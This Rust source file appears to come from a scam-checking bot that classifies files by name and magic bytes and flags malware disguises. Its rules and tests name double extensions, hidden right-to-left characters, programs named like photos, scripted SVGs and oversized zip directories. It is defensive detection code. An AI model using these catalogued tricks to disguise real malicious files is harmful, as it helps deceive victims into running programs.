use std::io::Cursor;
use std::sync::LazyLock;

use regex::bytes::Regex;
use url::Url;

use super::inside::{self, OLE, Power};
use super::pictures::Pictures;
use super::{Check, Signal, Subject, khqr, maker, nested, packed, rar, scan};

pub(super) const RTF: &[u8] = br"{\rt";
/// Pictures up to this size get the full photo check instead.
pub const BIG_PICTURE_BYTES: usize = 10 * 1024 * 1024;
const MAX_ARCHIVE_ENTRIES: usize = 2_000;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum FileKind {
    Pdf,
    Image,
    Video,
    Audio,
    Text,
    Document,
    Archive,
    WindowsProgram,
    AndroidApp,
    OtherProgram,
    Script,
    WebPage,
    Shortcut,
    DiskImage,
    /// An iPhone configuration profile, used to install fake apps outside the App Store.
    IosProfile,
    /// Opens a Remote Desktop session on someone else's computer, sharing files with it.
    RemoteDesktop,
}

impl FileKind {
    /// Opening it runs code, or (for web pages) can show a fake login.
    pub fn is_dangerous(self) -> bool {
        matches!(
            self,
            Self::WindowsProgram
                | Self::AndroidApp
                | Self::OtherProgram
                | Self::Script
                | Self::WebPage
                | Self::Shortcut
                | Self::DiskImage
                | Self::IosProfile
                | Self::RemoteDesktop
        )
    }

    /// What scammers pretend a dangerous file is.
    fn is_harmless_looking(self) -> bool {
        matches!(
            self,
            Self::Pdf | Self::Image | Self::Video | Self::Audio | Self::Text | Self::Document
        )
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Detector {
    ClamAv,
    VirusTotal(u16),
    MalwareBazaar,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct FileInfo {
    pub name: String,
    pub real: Option<FileKind>,
    pub scans: Scans,
    pub unread: Option<Unread>,
    /// An app's package name, from its manifest.
    pub package: Option<String>,
    pub powers: Vec<Power>,
    /// Links found inside a PDF or web page, to check without opening them.
    pub links: Vec<Url>,
    /// Kinds of programs packed inside an archive.
    pub inside: Vec<FileKind>,
    /// QR codes in a PDF's pictures, or in a picture too big for the usual photo check.
    pub qrs: Vec<String>,
    pub pictures: Pictures,
}

/// What the bot got of the file's bytes.
#[derive(Debug, Clone, Copy)]
pub enum Content<'a> {
    Bytes(&'a [u8]),
    Unread(Unread),
}

/// Why the inside of a file couldn't be checked.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Unread {
    /// Over the download limit, in MB.
    TooBig(u32),
    DownloadFailed,
    /// An archive of a kind the bot can't open, or a damaged one.
    Archive,
    /// Locked with a password.
    Locked,
    /// A picture that is damaged, of a kind the bot can't open, or takes too much memory.
    Picture,
    /// Only some of what's inside was seen.
    Part,
    UnknownType,
}

impl Unread {
    /// Nothing inside was seen, so finding no signs says nothing about the file.
    pub fn hides_all(self) -> bool {
        matches!(
            self,
            Self::TooBig(_) | Self::DownloadFailed | Self::Archive | Self::Locked | Self::Picture
        )
    }
}

/// What the antivirus checks said; `None` means that check didn't run.
#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub struct Scans {
    pub clamav_clean: Option<bool>,
    pub virustotal: Option<VirusTotal>,
    /// Whether MalwareBazaar knows the file.
    pub malwarebazaar: Option<bool>,
    /// The same lookups for a program packed inside an archive.
    pub packed: Option<Packed>,
    /// The app, or one packed inside, is signed with the key of a known virus.
    pub made_with_virus: bool,
    /// ClamAV failed or ran out of time.
    pub unfinished: bool,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Packed {
    pub name: String,
    pub virustotal: Option<VirusTotal>,
    pub malwarebazaar: Option<bool>,
}

/// The name, fingerprint and makers of a program packed in an archive: archives are repacked all
/// the time, but the program inside is often already known.
pub fn packed_fingerprint(bytes: &[u8]) -> Option<(String, String, Vec<String>)> {
    if kind_from_bytes(bytes) != Some(FileKind::Archive) {
        return None;
    }
    let program = nested::program(bytes)?;
    let (print, makers) = (
        scan::fingerprint(&program.bytes),
        maker::makers(&program.bytes),
    );
    Some((program.name, print, makers))
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum VirusTotal {
    Unknown,
    Seen { malicious: u16, engines: u16 },
}

impl VirusTotal {
    /// Enough engines agree that it's a virus.
    pub fn confirmed(self) -> bool {
        matches!(self, Self::Seen { malicious: 3.., .. })
    }

    /// Enough to also blame whoever made it.
    pub fn undisputed(self) -> bool {
        matches!(
            self,
            Self::Seen {
                malicious: 10..,
                ..
            }
        )
    }
}

pub fn kind_from_name(name: &str) -> Option<FileKind> {
    let extension = saved_name(name).rsplit_once('.')?.1.trim();
    kind_from_extension(&extension.to_ascii_lowercase())
}

/// Windows drops dots and spaces at the end, so "photo.exe." is saved as a program.
fn saved_name(name: &str) -> &str {
    name.trim_end_matches(|c: char| c == '.' || c.is_whitespace())
}

/// An email saved as a file, with whatever is attached to it.
fn is_email(name: &str) -> bool {
    let name = saved_name(name).to_ascii_lowercase();
    [".eml", ".msg", ".emlx", ".mbox", ".oft"]
        .iter()
        .any(|end| name.ends_with(end))
}

fn kind_from_extension(extension: &str) -> Option<FileKind> {
    Some(match extension {
        "pdf" => FileKind::Pdf,
        "jpg" | "jpeg" | "jfif" | "png" | "gif" | "webp" | "heic" | "heif" | "avif" | "bmp"
        | "tif" | "tiff" => FileKind::Image,
        "mp4" | "m4v" | "mov" | "avi" | "mkv" | "3gp" | "webm" | "wmv" | "flv" | "mpg" | "mpeg" => {
            FileKind::Video
        }
        "mp3" | "m4a" | "wav" | "ogg" | "opus" | "aac" | "flac" | "wma" | "amr" => FileKind::Audio,
        "txt" | "csv" | "log" => FileKind::Text,
        "doc" | "docx" | "dot" | "dotx" | "xls" | "xlsx" | "xlsb" | "ppt" | "pptx" | "pps"
        | "ppsx" | "xlt" | "xltx" | "pot" | "potx" | "wbk" | "pub" | "xps" | "oxps" | "rtf"
        | "odt" | "ods" | "odp" | "epub" => FileKind::Document,
        "docm" | "xlsm" | "pptm" | "dotm" | "xltm" | "potm" | "ppsm" | "xlam" | "ppam" | "iqy"
        | "slk" | "one" | "onepkg" | "xla" | "xlm" | "ppa" | "sldm" | "odc" | "dqy" | "oqy"
        | "rqy" => FileKind::Script,
        "zip" | "zipx" | "rar" | "7z" | "tar" | "gz" | "tgz" | "bz2" | "xz" | "cab" | "arj"
        | "lzh" | "lha" | "ace" | "lz" | "zst" | "txz" | "tbz" | "tbz2" | "tzst" | "wim"
        | "001" | "r00" | "z01" | "egg" | "alz" | "uue" => FileKind::Archive,
        "exe" | "scr" | "msi" | "msp" | "com" | "pif" | "cpl" | "dll" | "xll" | "msix" | "appx"
        | "msixbundle" | "appxbundle" | "appinstaller" | "application" | "appref-ms" | "msc"
        | "msu" | "mst" | "diagcab" | "wll" | "accde" | "hlp" | "chm" | "reg" | "inf" | "scf"
        | "wsh" | "ade" | "adp" | "mde" | "xbap" | "xnk" | "shb" | "shs" | "theme"
        | "themepack" | "deskthemepack" | "ppkg" | "ocx" | "sys" | "drv" | "search-ms"
        | "appcontent-ms" | "gadget" | "library-ms" | "searchconnector-ms"
        | "settingcontent-ms" | "fxp" | "prg" | "grp" | "ins" | "isp" | "its" | "pcd" | "vsw"
        | "webpnp" | "mda" | "mdz" | "hpj" | "job" | "printerexport" | "vsmacros" => {
            FileKind::WindowsProgram
        }
        "apk" | "xapk" | "apks" | "apkm" | "aab" => FileKind::AndroidApp,
        "jar" | "jnlp" | "dmg" | "pkg" | "app" | "ipa" | "deb" | "rpm" | "appimage" | "elf"
        | "command" | "scpt" | "crx" | "xpi" | "vsix" | "run" | "mpkg" | "hap" | "flatpakref"
        | "snap" | "action" | "swf" => FileKind::OtherProgram,
        "bat" | "cmd" | "vbs" | "vbe" | "js" | "jse" | "wsf" | "ps1" | "psm1" | "ps1xml" | "sh"
        | "hta" | "ws" | "sct" | "au3" | "a3x" | "ahk" | "py" | "pyw" | "pyz" | "pyzw" | "vb"
        | "bas" | "wsc" | "csh" | "ksh" | "bash" | "zsh" | "pyc" | "pl" | "psd1" | "psc1"
        | "cdxml" | "msh" | "mshxml" | "mof" | "lua" | "xsl" | "xslt" | "applescript"
        | "terminal" | "workflow" => FileKind::Script,
        "html" | "htm" | "shtm" | "stm" | "svgz" | "shtml" | "xhtml" | "xht" | "mht" | "mhtml"
        | "svg" => FileKind::WebPage,
        "lnk" | "url" | "webloc" | "website" | "inetloc" | "fileloc" | "shortcut" | "desktop" => {
            FileKind::Shortcut
        }
        "rdp" => FileKind::RemoteDesktop,
        "iso" | "img" | "udf" | "vhd" | "vhdx" | "vmdk" | "vdi" | "nrg" | "daa" | "isz" => {
            FileKind::DiskImage
        }
        "mobileconfig" => FileKind::IosProfile,
        _ => return None,
    })
}

pub fn kind_from_mime(mime: &str) -> Option<FileKind> {
    Some(match mime {
        "application/vnd.android.package-archive" => FileKind::AndroidApp,
        "application/x-msdownload"
        | "application/x-dosexec"
        | "application/vnd.microsoft.portable-executable"
        | "application/x-msi" => FileKind::WindowsProgram,
        "application/java-archive"
        | "application/x-java-jnlp-file"
        | "application/x-apple-diskimage"
        | "application/vnd.debian.binary-package" => FileKind::OtherProgram,
        "application/x-sh" | "application/x-shellscript" | "application/hta" => FileKind::Script,
        "application/x-ms-shortcut" => FileKind::Shortcut,
        "application/pdf" => FileKind::Pdf,
        "application/x-apple-aspen-config" => FileKind::IosProfile,
        "text/html" | "application/xhtml+xml" | "image/svg+xml" => FileKind::WebPage,
        _ if mime.starts_with("image/") => FileKind::Image,
        _ if mime.starts_with("video/") => FileKind::Video,
        _ => return None,
    })
}

/// The real type, read from the first bytes, whatever the name says.
pub fn kind_from_bytes(bytes: &[u8]) -> Option<FileKind> {
    let starts = |magic: &[u8]| bytes.starts_with(magic);
    if starts(b"MZ") {
        return Some(FileKind::WindowsProgram);
    }
    // Linux and Mac programs, then deb, rpm, Mac installer and browser extension packages.
    const PROGRAMS: [&[u8]; 8] = [
        b"\x7fELF",
        b"\xca\xfe\xba\xbe",
        b"\xcf\xfa\xed\xfe",
        b"\xce\xfa\xed\xfe",
        b"!<arch>\ndebian",
        b"\xed\xab\xee\xdb",
        b"xar!",
        b"Cr24",
    ];
    if PROGRAMS.into_iter().any(starts) {
        return Some(FileKind::OtherProgram);
    }
    if starts(b"dex\n") {
        return Some(FileKind::AndroidApp);
    }
    if starts(b"vhdxfile") {
        return Some(FileKind::DiskImage);
    }
    if starts(b"PK\x03\x04") {
        return Some(zip_kind(bytes));
    }
    if is_installer(bytes) {
        return Some(FileKind::WindowsProgram);
    }
    if starts(OLE) || starts(RTF) {
        return Some(FileKind::Document);
    }
    if starts(b"%PDF") {
        return Some(FileKind::Pdf);
    }
    if starts(b"\xff\xd8\xff") || starts(b"\x89PNG") || starts(b"GIF8") {
        return Some(FileKind::Image);
    }
    if starts(b"RIFF") && bytes.get(8..12) == Some(b"WEBP") {
        return Some(FileKind::Image);
    }
    if bytes.get(4..8) == Some(b"ftyp") {
        return Some(FileKind::Video);
    }
    // Compiled help (.chm) runs scripts when opened.
    if starts(b"ITSF") {
        return Some(FileKind::WindowsProgram);
    }
    if starts(b"Rar!")
        || starts(packed::SEVEN_Z)
        || starts(packed::GZIP)
        || starts(b"MSCF")
        || starts(b"BZh")
        || starts(b"\xfd7zXZ\0")
        || starts(b"\x28\xb5\x2f\xfd")
        || packed::is_tar(bytes)
    {
        return Some(FileKind::Archive);
    }
    if starts(b"\x4c\x00\x00\x00\x01\x14\x02\x00") {
        return Some(FileKind::Shortcut);
    }
    if bytes.get(0x8001..0x8006) == Some(b"CD001") {
        return Some(FileKind::DiskImage);
    }
    // "#@~^" starts an encoded VBScript or JScript.
    if starts(b"#!") || starts(b"#@~^") {
        return Some(FileKind::Script);
    }
    let head = String::from_utf8_lossy(&bytes[..bytes.len().min(512)]).to_ascii_lowercase();
    let head = head.trim_start_matches('\u{feff}').trim_start();
    if head.starts_with("<!doctype html")
        || head.starts_with("<html")
        || head.starts_with("<script")
    {
        return Some(FileKind::WebPage);
    }
    if ["<svg", "<?xml", "<!--", "<!doctype svg"]
        .iter()
        .any(|start| head.starts_with(start))
        && head.contains("<svg")
        && !head.contains("<html")
    {
        let drawing = &bytes[..bytes.len().min(MAX_SVG_BYTES)];
        return Some(match ACTIVE_SVG.is_match(drawing) {
            true => FileKind::WebPage,
            false => FileKind::Image,
        });
    }
    None
}

const MAX_SVG_BYTES: usize = 20 * 1024 * 1024;
/// What makes a drawing act like a web page: scripts, forms and links.
static ACTIVE_SVG: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i-u)<script|<foreignobject|<iframe|<a\s|\son[a-z]+\s*=|javascript:")
        .expect("valid regex")
});

/// An .msi, .msp or .mst, told from an old Office document by the class id of its root folder.
fn is_installer(bytes: &[u8]) -> bool {
    let class = || {
        let shift = u16::from_le_bytes(bytes.get(0x1e..0x20)?.try_into().ok()?);
        let sector = u32::from_le_bytes(bytes.get(0x30..0x34)?.try_into().ok()?);
        let at = (sector as usize)
            .checked_add(1)?
            .checked_mul(1usize.checked_shl(shift.into())?)?
            .checked_add(0x50)?;
        bytes.get(at..at.checked_add(16)?)
    };
    bytes.starts_with(OLE)
        && class().is_some_and(|class| {
            matches!(class[0], 0x82 | 0x84 | 0x86)
                && class[1..] == *b"\x10\x0c\0\0\0\0\0\xc0\0\0\0\0\0\0\x46"
        })
}

fn zip_kind(bytes: &[u8]) -> FileKind {
    let names = archive_entries(bytes).map(|entries| entries.names);
    let has = |wanted: &str| {
        names
            .as_ref()
            .is_some_and(|names| names.iter().any(|name| name == wanted))
    };
    if has("AndroidManifest.xml") {
        FileKind::AndroidApp
    } else if has("[Content_Types].xml") {
        FileKind::Document
    } else if has("META-INF/MANIFEST.MF") {
        FileKind::OtherProgram
    } else {
        FileKind::Archive
    }
}

#[derive(Default)]
pub(super) struct Entries {
    pub(super) names: Vec<String>,
    /// Types read from the contents, for a file packed without its name.
    pub(super) kinds: Vec<FileKind>,
    pub(super) encrypted: bool,
    /// Not everything in the archive could be listed.
    pub(super) cut: bool,
    /// A hidden stream's name climbs out of the folder.
    pub(super) escapes: bool,
}

// The zip library reads a zip's whole directory into memory before anything else, so a 150 MB zip
// of a million tiny entries would cost hundreds of MB. Real apps and documents have far fewer.
const MAX_ZIP_ENTRIES: u16 = 50_000;
const MAX_ZIP_DIRECTORY_BYTES: u32 = 16 * 1024 * 1024;
const ZIP_END_SEARCH_BYTES: usize = 22 + 65_535;

/// Opens a zip only when its end record declares a directory of sane size; zip64 archives are left unread.
pub(super) fn open_zip(bytes: &[u8]) -> Option<zip::ZipArchive<Cursor<&[u8]>>> {
    let tail = bytes.len().saturating_sub(ZIP_END_SEARCH_BYTES);
    let end = tail
        + bytes[tail..]
            .windows(4)
            .rposition(|window| window == b"PK\x05\x06")?;
    let entries = u16::from_le_bytes(bytes.get(end + 10..end + 12)?.try_into().ok()?);
    let directory = u32::from_le_bytes(bytes.get(end + 12..end + 16)?.try_into().ok()?);
    if entries > MAX_ZIP_ENTRIES || directory > MAX_ZIP_DIRECTORY_BYTES {
        return None;
    }
    zip::ZipArchive::new(Cursor::new(bytes)).ok()
}

fn archive_entries(bytes: &[u8]) -> Option<Entries> {
    let max = MAX_ARCHIVE_ENTRIES;
    let mut entries = if bytes.starts_with(b"Rar!") {
        rar::entries(bytes, max)
    } else if bytes.starts_with(packed::SEVEN_Z) {
        packed::sevenz_entries(bytes, max)
    } else if bytes.starts_with(packed::GZIP) {
        packed::gzip_entries(bytes, max)
    } else if packed::is_tar(bytes) {
        Some(packed::tar_entries(bytes, bytes.len() as u64, max))
    } else {
        zip_entries(bytes)
    }?;
    entries.cut |= entries.names.len() >= max;
    Some(entries)
}

fn zip_entries(bytes: &[u8]) -> Option<Entries> {
    let mut archive = open_zip(bytes)?;
    let count = archive.len().min(MAX_ARCHIVE_ENTRIES);
    let mut names = Vec::with_capacity(count);
    let mut encrypted = false;
    for index in 0..count {
        let Ok(entry) = archive.by_index_raw(index) else {
            continue;
        };
        encrypted |= entry.encrypted();
        if let Ok(name) = entry.name() {
            names.push(name.into_owned());
        }
    }
    Some(Entries {
        names,
        encrypted,
        // Another zip in front: some apps unpack that one, others the one listed here.
        cut: archive.offset() > 0,
        ..Entries::default()
    })
}

pub fn is_program(kind: FileKind) -> bool {
    kind.is_dangerous() && kind != FileKind::WebPage
}

/// A program that people pass around to install or open, unlike homework code or a saved page.
pub fn is_installable(kind: FileKind) -> bool {
    is_program(kind) && kind != FileKind::Script
}

/// Whether a file's name or stated type says that it is a program, or something to unpack one from.
pub fn may_bring_program(name: &str, mime: Option<&str>) -> bool {
    [kind_from_name(name), mime.and_then(kind_from_mime)]
        .into_iter()
        .flatten()
        .any(|kind| is_program(kind) || matches!(kind, FileKind::Archive | FileKind::DiskImage))
}

/// What a program in an archive pretends to be. Code projects are full of names like "app.log.py".
pub(super) fn disguise_inside(name: &str) -> Option<Signal> {
    let real = kind_from_name(name).filter(|&kind| is_program(kind))?;
    let shown = decoy_extension(name).or_else(|| named_like_media(name, real))?;
    (real != FileKind::Script || shown != FileKind::Text)
        .then_some(Signal::DisguisedInArchive { shown, real })
}

fn flips_text(name: &str) -> bool {
    name.chars().any(|c| {
        matches!(c, '\u{202A}'..='\u{202E}' | '\u{2066}'..='\u{2069}' | '\u{200E}' | '\u{200F}')
    })
}

fn climbs_out(name: &str) -> bool {
    name.split(['/', '\\']).any(|part| part == "..")
}

/// Name tricks, the real type behind the name, and what's packed inside an archive.
pub fn inspect(name: &str, mime: Option<&str>, content: Content, scans: Scans) -> Check {
    let (bytes, mut unread) = match content {
        Content::Bytes(bytes) => (Some(bytes), None),
        Content::Unread(why) => (None, Some(why)),
    };
    let mut signals = Vec::new();
    if flips_text(name) {
        signals.push(Signal::HiddenFileName);
    }

    let named = kind_from_name(name);
    // An .apk or .jar is a zip inside, and an .msi or .msix an Office-style container, so the name wins.
    let real = match (bytes.and_then(kind_from_bytes), named) {
        (Some(FileKind::Archive), Some(named)) if named.is_dangerous() => Some(named),
        (
            Some(FileKind::Document),
            Some(named @ (FileKind::WindowsProgram | FileKind::OtherProgram)),
        ) => Some(named),
        (Some(real), _) => Some(real),
        // Downloaders name videos after their site, like "y2mate.com".
        (None, _) if bytes.is_none() && named_after_a_site(name) && mime.is_some_and(is_media) => {
            mime.and_then(kind_from_mime).or(Some(FileKind::Audio))
        }
        (None, _) => {
            let stated = [mime.and_then(kind_from_mime), named];
            let mut kinds = stated.into_iter().flatten();
            let dangerous = kinds.clone().find(|kind| kind.is_dangerous());
            dangerous.or_else(|| kinds.next())
        }
    };
    let decoy = decoy_extension(name)
        .or(named.filter(|kind| kind.is_harmless_looking()))
        .or_else(|| named_like_media(name, real?));
    match (decoy, real) {
        (Some(shown), Some(real)) if shown != real && real.is_dangerous() => {
            signals.push(Signal::DisguisedFile { shown, real });
        }
        (_, Some(real)) if real.is_dangerous() => signals.push(Signal::DangerousFile(real)),
        _ => {}
    }

    match (real, super::link::app_brand(name)) {
        (Some(FileKind::AndroidApp | FileKind::WindowsProgram), Some(brand)) => {
            signals.push(Signal::FakeBankApp(brand));
        }
        (Some(FileKind::WebPage), Some(brand)) => signals.push(Signal::BrandClaim(brand)),
        _ => {}
    }

    let inside = match (real, bytes) {
        (Some(FileKind::Image), Some(bytes)) if bytes.len() > BIG_PICTURE_BYTES => {
            let qrs = khqr::payloads_from_image(bytes);
            if qrs.is_none() {
                unread = Some(Unread::Picture);
            }
            inside::Inside {
                qrs: qrs.unwrap_or_default(),
                cut: true,
                ..inside::Inside::default()
            }
        }
        (Some(real), Some(bytes)) => inside::look(real, bytes),
        _ => inside::Inside::default(),
    };
    let mut programs = Vec::new();
    if real == Some(FileKind::Archive)
        && let Some(bytes) = bytes
    {
        let entries = archive_entries(bytes).unwrap_or_else(|| Entries {
            cut: true,
            ..Entries::default()
        });
        let within = &inside.nested.entries;
        let names: Vec<&String> = entries.names.iter().chain(&within.names).collect();
        let renamed = &inside.nested.programs;
        let kinds: Vec<FileKind> = names
            .iter()
            .filter_map(|name| kind_from_name(name))
            .chain(entries.kinds)
            .chain(renamed.iter().map(|&(_, kind)| kind))
            .collect();
        for &kind in &kinds {
            if is_program(kind) && !programs.contains(&kind) {
                programs.push(kind);
            }
        }
        let dressed_up = |(name, real): &(String, FileKind)| {
            let shown = kind_from_name(name).filter(|kind| kind.is_harmless_looking())?;
            Some(Signal::DisguisedInArchive { shown, real: *real })
        };
        let disguised = names.iter().find_map(|name| disguise_inside(name));
        if let Some(disguised) = disguised.or_else(|| renamed.iter().find_map(dressed_up)) {
            signals.push(disguised);
        } else if !programs.is_empty() {
            signals.push(Signal::ProgramInArchive);
        }
        let program_named = |trick: fn(&str) -> bool| {
            names
                .iter()
                .any(|name| trick(name) && kind_from_name(name).is_some_and(is_program))
        };
        if program_named(flips_text) {
            signals.push(Signal::HiddenFileName);
        }
        if entries.escapes || within.escapes || program_named(climbs_out) {
            signals.push(Signal::EscapingArchive);
        }
        let encrypted = entries.encrypted || within.encrypted;
        if encrypted {
            signals.push(Signal::LockedArchive);
        }
        unread = if encrypted {
            Some(Unread::Locked)
        } else if entries.cut && kinds.is_empty() && entries.names.is_empty() {
            Some(Unread::Archive)
        } else if entries.cut || within.cut {
            Some(Unread::Part)
        } else {
            None
        };
    }

    signals.extend(inside.signals);
    if inside.locked {
        signals.push(Signal::LockedDocument);
        unread = Some(Unread::Locked);
    } else if inside.cut {
        unread = unread.or(Some(Unread::Part));
    } else if bytes.is_some_and(|bytes| is_email(name) || real.is_none() && !is_plain_text(bytes)) {
        unread = Some(Unread::UnknownType);
    }

    lookup_signals(scans.virustotal, scans.malwarebazaar, &mut signals);
    if let Some(packed) = &scans.packed {
        lookup_signals(packed.virustotal, packed.malwarebazaar, &mut signals);
    }
    if scans.clamav_clean == Some(false) {
        signals.push(Signal::KnownMalware(Detector::ClamAv));
    }
    if scans.made_with_virus {
        signals.push(Signal::VirusMaker);
    }
    let mut unique = Vec::with_capacity(signals.len());
    for signal in signals {
        if !unique.contains(&signal) {
            unique.push(signal);
        }
    }

    Check {
        subject: Subject::File(Box::new(FileInfo {
            name: name.to_owned(),
            real,
            scans,
            unread,
            package: inside.package,
            powers: inside.powers,
            links: inside.links,
            inside: programs,
            qrs: inside.qrs,
            pictures: inside.pictures,
        })),
        signals: unique,
    }
}

fn named_after_a_site(name: &str) -> bool {
    let end = name.rsplit_once('.').map(|(_, end)| end.trim());
    end.is_some_and(|end| end.eq_ignore_ascii_case("com"))
        && decoy_extension(name).is_none()
        && super::link::app_brand(name).is_none()
}

fn is_media(mime: &str) -> bool {
    mime.starts_with("video/") || mime.starts_with("audio/")
}

fn is_plain_text(bytes: &[u8]) -> bool {
    let head = &bytes[..bytes.len().min(4096)];
    // The cut can fall in the middle of a letter.
    let whole = match std::str::from_utf8(head) {
        Ok(_) => true,
        Err(error) => error.error_len().is_none(),
    };
    whole
        && !head
            .iter()
            .any(|byte| byte.is_ascii_control() && !byte.is_ascii_whitespace())
}

fn lookup_signals(virustotal: Option<VirusTotal>, bazaar: Option<bool>, signals: &mut Vec<Signal>) {
    match virustotal {
        Some(seen @ VirusTotal::Seen { malicious, .. }) if seen.confirmed() => {
            signals.push(Signal::KnownMalware(Detector::VirusTotal(malicious)));
        }
        Some(VirusTotal::Seen { malicious, .. }) if malicious > 0 => {
            signals.push(Signal::FlaggedByFewEngines(malicious));
        }
        _ => {}
    }
    if bazaar == Some(true) {
        signals.push(Signal::KnownMalware(Detector::MalwareBazaar));
    }
}

/// The harmless-looking extension in front of the real one, as in "photo.jpg.exe".
fn decoy_extension(name: &str) -> Option<FileKind> {
    let mut parts = saved_name(name).rsplit('.');
    let last = parts.next()?;
    let before = parts.next()?;
    parts.next()?;
    let real = kind_from_extension(&last.trim().to_ascii_lowercase())?;
    let shown = kind_from_extension(&before.trim().to_ascii_lowercase())?;
    (real.is_dangerous() && shown.is_harmless_looking()).then_some(shown)
}

static PHOTO_NAME: LazyLock<regex::Regex> = LazyLock::new(|| {
    regex::Regex::new(concat!(
        r"^(?:whatsapp )?(?:img|dsc|pxl|screenshot|photos?|images?|pictures?) ?\d[\d ]{2,}(?:at [\d ]+|wa\d+)?$",
        r"|(?:^| )\d{1,3} ?(?:photos?|pics?|pictures?|images?|រូបថត|រូបភាព|រូប|សន្លឹក)$",
        r"|^(?:រូបថត|រូបភាព)|^រូប(?: |$)",
    ))
    .expect("valid regex")
});

static VIDEO_NAME: LazyLock<regex::Regex> = LazyLock::new(|| {
    regex::Regex::new(concat!(
        r"^(?:whatsapp )?(?:vid|videos?) ?\d[\d ]{2,}(?:at [\d ]+|wa\d+)?$",
        r"|(?:^| )\d{1,3} ?(?:videos?|clips?|វីដេអូ)$",
        r"|^វីដេអូ",
    ))
    .expect("valid regex")
});

/// What a program named like photos or a video pretends to be, as in "2026_12_23_6_photos.exe".
fn named_like_media(name: &str, real: FileKind) -> Option<FileKind> {
    if !is_installable(real) {
        return None;
    }
    let base = name.rsplit(['/', '\\']).next()?;
    let stem = base.rsplit_once('.').map_or(base, |(stem, _)| stem);
    let words = stem
        .split(|c: char| c.is_whitespace() || "_-.,()[]+".contains(c))
        .filter(|word| !word.is_empty())
        .collect::<Vec<_>>()
        .join(" ")
        .to_lowercase();
    if PHOTO_NAME.is_match(&words) {
        Some(FileKind::Image)
    } else {
        VIDEO_NAME.is_match(&words).then_some(FileKind::Video)
    }
}

#[cfg(test)]
pub(crate) mod tests {
    use std::time::Instant;

    use super::super::pictures;
    use super::*;
    use crate::analyzers::inside::tests::zipped;

    fn signals(name: &str, bytes: &[u8]) -> Vec<Signal> {
        inspect(name, None, Content::Bytes(bytes), Scans::default()).signals
    }

    fn disguised_inside(shown: FileKind, real: FileKind) -> Signal {
        Signal::DisguisedInArchive { shown, real }
    }

    fn unread(name: &str, bytes: &[u8]) -> Option<Unread> {
        let check = inspect(name, None, Content::Bytes(bytes), Scans::default());
        let Subject::File(info) = check.subject else {
            panic!("expected a file");
        };
        info.unread
    }

    pub(crate) fn sevenz_with(files: &[(&str, &[u8])]) -> Vec<u8> {
        use sevenz_rust2::{ArchiveEntry, ArchiveWriter};
        let mut writer = ArchiveWriter::new(Cursor::new(Vec::new())).unwrap();
        for (name, contents) in files {
            writer
                .push_archive_entry(ArchiveEntry::new_file(name), Some(*contents))
                .unwrap();
        }
        writer.finish().unwrap().into_inner()
    }

    pub(crate) fn tar_with(files: &[(&str, &[u8])]) -> Vec<u8> {
        let mut builder = tar::Builder::new(Vec::new());
        for (name, contents) in files {
            let mut header = tar::Header::new_gnu();
            header.set_size(contents.len() as u64);
            header.set_cksum();
            builder.append_data(&mut header, name, *contents).unwrap();
        }
        builder.into_inner().unwrap()
    }

    pub(crate) fn gzipped(name: Option<&str>, contents: &[u8]) -> Vec<u8> {
        use std::io::Write;
        let mut builder = flate2::GzBuilder::new();
        if let Some(name) = name {
            builder = builder.filename(name);
        }
        let mut encoder = builder.write(Vec::new(), flate2::Compression::fast());
        encoder.write_all(contents).unwrap();
        encoder.finish().unwrap()
    }

    fn zip_with(entries: &[(&str, bool)]) -> Vec<u8> {
        let mut out = Vec::new();
        let mut central = Vec::new();
        for (name, encrypted) in entries {
            let offset = out.len() as u32;
            let flags: u16 = if *encrypted { 1 } else { 0 };
            let header = |signature: &[u8], central: bool| {
                let mut h = signature.to_vec();
                if central {
                    h.extend_from_slice(&20u16.to_le_bytes());
                }
                h.extend_from_slice(&20u16.to_le_bytes());
                h.extend_from_slice(&flags.to_le_bytes());
                h.extend_from_slice(&[0; 2 + 4 + 4 + 4 + 4]);
                h.extend_from_slice(&(name.len() as u16).to_le_bytes());
                h.extend_from_slice(&0u16.to_le_bytes());
                if central {
                    h.extend_from_slice(&[0; 2 + 2 + 2 + 4]);
                    h.extend_from_slice(&offset.to_le_bytes());
                }
                h.extend_from_slice(name.as_bytes());
                h
            };
            out.extend(header(b"PK\x03\x04", false));
            central.extend(header(b"PK\x01\x02", true));
        }
        let start = out.len() as u32;
        out.extend_from_slice(&central);
        out.extend_from_slice(b"PK\x05\x06");
        out.extend_from_slice(&[0; 4]);
        let count = entries.len() as u16;
        out.extend_from_slice(&count.to_le_bytes());
        out.extend_from_slice(&count.to_le_bytes());
        out.extend_from_slice(&(central.len() as u32).to_le_bytes());
        out.extend_from_slice(&start.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out
    }

    #[test]
    fn zips_with_huge_directories_are_not_opened() {
        let mut bomb = zip_with(&[("a.txt", false)]);
        let end = bomb.len() - 22;
        bomb[end + 10..end + 12].copy_from_slice(&60_000u16.to_le_bytes());
        assert!(open_zip(&bomb).is_none());
        assert!(open_zip(&zip_with(&[("a.txt", false)])).is_some());
        assert_eq!(kind_from_bytes(&bomb), Some(FileKind::Archive));
    }

    #[test]
    fn containers_named_as_programs_and_macro_documents_are_flagged() {
        let mut msi = OLE.to_vec();
        msi.extend_from_slice(&[0; 64]);
        assert_eq!(
            signals("setup.msi", &msi),
            [Signal::DangerousFile(FileKind::WindowsProgram)]
        );
        assert!(signals("report.doc", &msi).is_empty());
        let docm = zipped(&[
            ("[Content_Types].xml", b"<Types/>"),
            ("word/vbaProject.bin", b"x"),
        ]);
        assert_eq!(signals("invoice.docm", &docm), [Signal::MacroDocument]);
        let docx = zipped(&[("[Content_Types].xml", b"<Types/>")]);
        assert!(signals("invoice.docx", &docx).is_empty());
    }

    #[test]
    fn content_reveals_the_real_type() {
        assert_eq!(
            kind_from_bytes(b"MZ\x90\x00"),
            Some(FileKind::WindowsProgram)
        );
        assert_eq!(kind_from_bytes(b"%PDF-1.7"), Some(FileKind::Pdf));
        assert_eq!(kind_from_bytes(b"\xff\xd8\xff\xe0"), Some(FileKind::Image));
        assert_eq!(
            kind_from_bytes(b"  <!DOCTYPE html><title>x"),
            Some(FileKind::WebPage)
        );
